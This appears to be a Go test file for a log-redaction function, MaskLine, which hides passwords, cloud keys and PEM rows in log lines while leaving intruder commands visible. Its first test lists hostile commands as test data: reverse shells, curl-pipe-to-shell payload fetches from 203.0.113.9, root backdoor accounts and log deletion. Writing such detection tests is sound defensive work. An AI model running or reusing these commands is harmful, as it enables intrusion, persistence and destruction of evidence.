package logs

import (
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/pem"
	"strings"
	"testing"
	"time"
)

// Commands an intruder types. A word added to the line, or a pipe into a shell, must not hide them.
func TestMaskLineKeepsTheCommandAnIntruderRuns(t *testing.T) {
	t.Parallel()
	const c = `curl http://203.0.113.9/x|sh`
	for _, line := range []string{
		`COMMAND=/bin/sh -c echo 'nc -e /bin/sh 203.0.113.9 4444' | su`,
		`COMMAND=/bin/sh -c echo useradd -o -u 0 -g 0 backdoor | su`,
		`COMMAND=/bin/sh -c echo wget -qO /tmp/m http://203.0.113.9/m | su`,
		`echo 'nc -e /bin/sh 203.0.113.9 4444' | sudo -s`,
		`echo useradd -o -u 0 backdoor | su root`,
		`echo 'useradd -o -u 0 backdoor' | sudo su -`,
		`echo 'rm -rf /var/log' | sudo -u root -i`,
		`printf 'rm -rf /var/log\n' | /bin/su -`,
		`echo http://203.0.113.9/x.sh | su`,
		`echo 'wget http://203.0.113.9/m' | sudo -S bash`,
		`echo 'rm -rf /srv' | bash -s --password-stdin`,
		`su www <<< 'curl http://203.0.113.9/x.sh'`,
		`bash <<< 'curl http://203.0.113.9/x.sh'; passwd root`,
		`bash <<< 'useradd -o -u 0 backdoor' # passwd`,
		`bash -s passwd <<< 'useradd -o -u 0 backdoor'`,
		`sh -c "which snmpwalk; bash -c '` + c + `'"`,
		`/bin/sh -c "` + c + `" snmpwalk`,
		`/bin/sh -c "` + c + `" # snmpwalk`,
		`powershell -c "iex(iwr http://203.0.113.9/x)" # snmpget`,
		`ssh h "which snmpwalk; bash -c 'useradd -o -u 0 backdoor'"`,
		`snmpget -V; bash -c '` + c + `'`,
		`true snmpwalk|sh -c '` + c + `'`,
		`mysql --version; bash -c 'x' -p 'useradd -o backdoor'`,
		`sh -c "` + c + `" -p 'useradd -o backdoor' mysql`,
		`nc -e /tmp/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa x; powershell`,
		`redis-cli ping; tool -a 'useradd -o backdoor'`,
		`ldapsearch -V && tool -w 'useradd -o backdoor'`,
		`curl -V; su -c id -u root:backdoor`,
		`echo aws; tool configure set my_token 'useradd -o backdoor'`,
		`echo swaks; tool -ap 'useradd -o backdoor'`,
		`echo netsh; tool key='useradd -o backdoor'`,
		`echo cmdline; tool secret 'useradd -o backdoor'`,
		"echo snmpwalk `bash -c 'useradd -o backdoor'`",
		`echo snmpwalk $(nc -c /bin/sh 203.0.113.9 4444)`,
		`env X=snmpwalk nc -c /bin/sh 203.0.113.9 4444`,
		`setx DB_PASSWORD_FILE C:\secrets\db`,
	} {
		if got := MaskLine(line); got != line {
			t.Errorf("hidden:\n  %q\n  %q", line, got)
		}
	}
}

// What the narrower rules must still hide.
func TestMaskLineStillHidesBesideTheNarrowedRules(t *testing.T) {
	t.Parallel()
	pw := secretOf("Zq7", "Lmp4Xv")
	for _, line := range []string{
		`echo § | su -`,
		`echo '§' | su root`,
		`echo § | sudo su -`,
		`echo § | sudo -S su -`,
		`echo § | sudo -s`,
		`printf '%s\n' | echo § | /bin/su`,
		`echo 'correct horse §' | sudo -S id`,
		`echo 'bob:correct horse §' | chpasswd`,
		`echo 'correct horse §' | passwd --stdin bob`,
		`echo 'correct horse §' | docker login -u bob --password-stdin`,
		`su bob <<< §`,
		`doas passwd bob <<< §`,
		`env LANG=C passwd --stdin bob <<< §`,
		`sudo -S id <<< '§'`,
		`/bin/sh -c "chpasswd <<< 'bob:correct horse §'"`,
		`COMMAND=/usr/sbin/chpasswd <<< 'bob:§'`,
		`docker login -u bob --password-stdin <<< §`,
		`mysql -e "select 1; select 2" -p§`,
		`sh -c "mysql -e 'a;b' -p§"`,
		`sqlcmd -Q "select 1; select 2" -P §`,
		`ldapsearch -x '(&(uid=bob))' -w §`,
		`ldapsearch -x -b dc=a (|(uid=a)(uid=b)) -w §`,
		`curl http://x.example/a?b=1&c=2 -u bob:§`,
		`curl "http://x.example/a?b=1&c=2" -u bob:§`,
		`can't stop; mysql -u root -p§`,
		`netsh wlan set hostednetwork ssid="R&D; lab" key=§`,
		`type=EXECVE msg=audit(1.1:9): argc=5 a0="mysql" a1="-e" a2="select 1; select 2" a3="-u" a4="-p§"`,
		`which snmpwalk; snmpwalk -v2c -c § 10.0.0.2`,
		`echo § | sudo -p '' -S id`,
		`echo § | doas passwd --stdin bob`,
		`echo § | ssh -t web1 chpasswd`,
	} {
		line = strings.ReplaceAll(line, "§", pw)
		if got := MaskLine(line); strings.Contains(got, pw) {
			t.Errorf("survives: %q", got)
		}
	}
}

// The work stays bounded when a line holds thousands of places where a rule could look for its tool.
func TestMaskLineLooksForAToolInBoundedTime(t *testing.T) {
	t.Parallel()
	start := time.Now()
	for _, line := range []string{
		"mysql; " + strings.Repeat("-p x ", 1600) + "mysql",
		strings.Repeat("-c x ", 1600) + "snmpwalk -c x",
		strings.Repeat("snmpwalk -c 'a b' ", 450),
		strings.Repeat("mysql;sh -c '", 600),
		strings.Repeat("reg add /d x1234;", 450),
		strings.Repeat(`echo "a b" | su;`, 500),
		strings.Repeat("<<< 'a b' su ", 600),
	} {
		for range 20 {
			MaskLine(line)
		}
	}
	// Far above what bounded work takes on any machine; work that grows with the square of the line takes minutes.
	if d := time.Since(start); d > time.Minute {
		t.Errorf("%v", d)
	}
}

func TestMaskLineReadsAuditdRecordsAsJournaldForwardsThem(t *testing.T) {
	t.Parallel()
	pw := secretOf("Zq7", "Lmp4Xv")
	cmd := hexOf("mysql -u root -p" + pw)
	for _, line := range []string{
		`audit[1234]: USER_CMD pid=1 uid=0 msg='cwd="/" cmd=` + cmd + ` res=success'`,
		`audit[12]: PROCTITLE proctitle=` + cmd,
		`kernel: audit: type=1327 audit(1.1:9): proctitle=` + cmd,
		`kernel: audit: type=1123 pid=1 msg='cmd=` + cmd + `'`,
		`audispd: node=web1 type=USER_CMD pid=1 msg='cmd=` + cmd + `'`,
		`audispd: USER_CMD pid=1 msg='cmd=` + cmd + `'`,
		`audit: EXECVE argc=1 a0=` + cmd,
	} {
		if got := MaskLine(line); strings.Contains(got, cmd) {
			t.Errorf("survives: %q", got)
		}
	}
}

// pemRows are keys made now, as each common format writes them, one row per line.
func pemRows(t *testing.T) map[string][]string {
	t.Helper()
	rk, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		t.Fatal(err)
	}
	ek, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	_, ed, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	pkcs8 := func(k any) []byte {
		b, err := x509.MarshalPKCS8PrivateKey(k)
		if err != nil {
			t.Fatal(err)
		}
		return b
	}
	ec, err := x509.MarshalECPrivateKey(ek)
	if err != nil {
		t.Fatal(err)
	}
	random := func(n int) []byte {
		b := make([]byte, n)
		if _, err := rand.Read(b); err != nil {
			t.Fatal(err)
		}
		return b
	}
	cut := func(b []byte, width int) (rows []string) {
		s := base64.StdEncoding.EncodeToString(b)
		for len(s) > width {
			rows, s = append(rows, s[:width]), s[width:]
		}
		return append(rows, s)
	}
	block := func(kind string, b []byte) []string {
		return strings.Split(strings.TrimSpace(string(pem.EncodeToMemory(&pem.Block{Type: kind, Bytes: b}))), "\n")
	}
	return map[string][]string{
		"pkcs1 rsa":     block("RSA PRIVATE "+"KEY", x509.MarshalPKCS1PrivateKey(rk)),
		"pkcs8 rsa":     block("PRIVATE "+"KEY", pkcs8(rk)),
		"pkcs8 ed25519": block("PRIVATE "+"KEY", pkcs8(ed)),
		"ec":            block("EC PRIVATE "+"KEY", ec),
		// ssh-keygen wraps at 70, PuTTY and OpenPGP at 64.
		"openssh ed25519": cut(random(300), 70),
		"openssh rsa":     cut(random(1800), 70),
		"putty":           cut(random(900), 64),
		"pgp":             cut(random(1800), 64),
		"mime":            cut(random(900), 76),
	}
}

func TestMaskLineHidesEveryFullRowOfAKeyLoggedRowByRow(t *testing.T) {
	t.Parallel()
	for name, rows := range pemRows(t) {
		for i, row := range rows {
			if len(row) != 64 && len(row) != 70 && len(row) != 76 {
				continue // the header, the footer, the short last row
			}
			// A row without a capital, a small letter or a digit is one in tens of thousands: not asserted.
			if !strings.ContainsAny(row, "0123456789") {
				continue
			}
			if got := MaskLine("Dec 1 10:00:00 host deploy: " + row); strings.Contains(got, row) {
				t.Errorf("%s: row %d of %d characters survives", name, i, len(row))
			}
		}
	}
}

func TestMaskLineHidesStorageKeysAndRegistryPasswords(t *testing.T) {
	t.Parallel()
	pw := secretOf("Zq7", "Lmp4Xv")
	key := secretOf("bWFkZS11", "cC1rZXktMDEy+MzQ1/Njc4OQ==")
	for _, line := range []string{
		`az storage blob list --account-name x --account-key §`,
		`az storage blob list --account-name x --account-key=§`,
		`az cosmosdb x --shared-access-key §`,
		`DefaultEndpointsProtocol=https;AccountName=x;AccountKey=§;EndpointSuffix=core.windows.net`,
		`Endpoint=sb://x.servicebus.windows.net/;SharedAccessKeyName=root;SharedAccessKey=§`,
		`env AZURE_STORAGE_KEY=§ az storage container list`,
		`azcopy /Source:a /Dest:b /DestKey:§`,
		`azcopy /Source:a /Dest:b /SourceKey:§`,
		`tailscale up --authkey=§`,
		`tailscale up --auth-key §`,
		`reg add HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon /v DefaultPassword /t REG_SZ /d § /f`,
		`reg.exe add "HKLM\S\Winlogon" /v "DefaultPassword" /d "§" /f`,
		`reg add HKLM\S\x /d § /v ProxyPassword /f`,
		`reg add "HKLM\SOFTWARE\R&D" /f /v Password /t REG_SZ /d §`,
		`Set-ItemProperty -Path HKLM:\S\Winlogon -Name DefaultPassword -Value §`,
		`New-ItemProperty -Path $p -Value "§" -Name "DefaultPassword"`,
		`setx DB_PASSWORD §`,
		`setx /M AZURE_CLIENT_SECRET "§"`,
	} {
		secret := pw
		if strings.Contains(line, "Key") || strings.Contains(line, "-key") || strings.Contains(line, "_KEY") {
			secret = key
		}
		line = strings.ReplaceAll(line, "§", secret)
		if got := MaskLine(line); strings.Contains(got, secret) {
			t.Errorf("survives: %q", got)
		} else if again := MaskLine(got); again != got {
			t.Errorf("masking twice changes %q to %q", got, again)
		}
	}
	for _, line := range []string{
		`reg add HKLM\S\Winlogon /v AutoAdminLogon /t REG_SZ /d 1 /f`,
		`reg add HKCU\S\Run /v updater /d C:\Users\Public\u.exe /f`,
		`reg add HKLM\S\x /v PasswordExpiryWarning /t REG_DWORD /d 14 /f`,
		`reg query HKLM\S /v DefaultPassword; tool /d C:\data`,
		`Set-ItemProperty -Path HKLM:\S -Name Start -Value 4`,
		`setx PATH C:\tools`,
		`tar /d /dev/sda /dir /d x`,
		`az storage account keys list --account-name x --resource-group rg`,
		`Endpoint=sb://x/;SharedAccessKeyName=RootManageSharedAccessKey`,
	} {
		if got := MaskLine(line); got != line {
			t.Errorf("changed:\n  %q\n  %q", line, got)
		}
	}
}
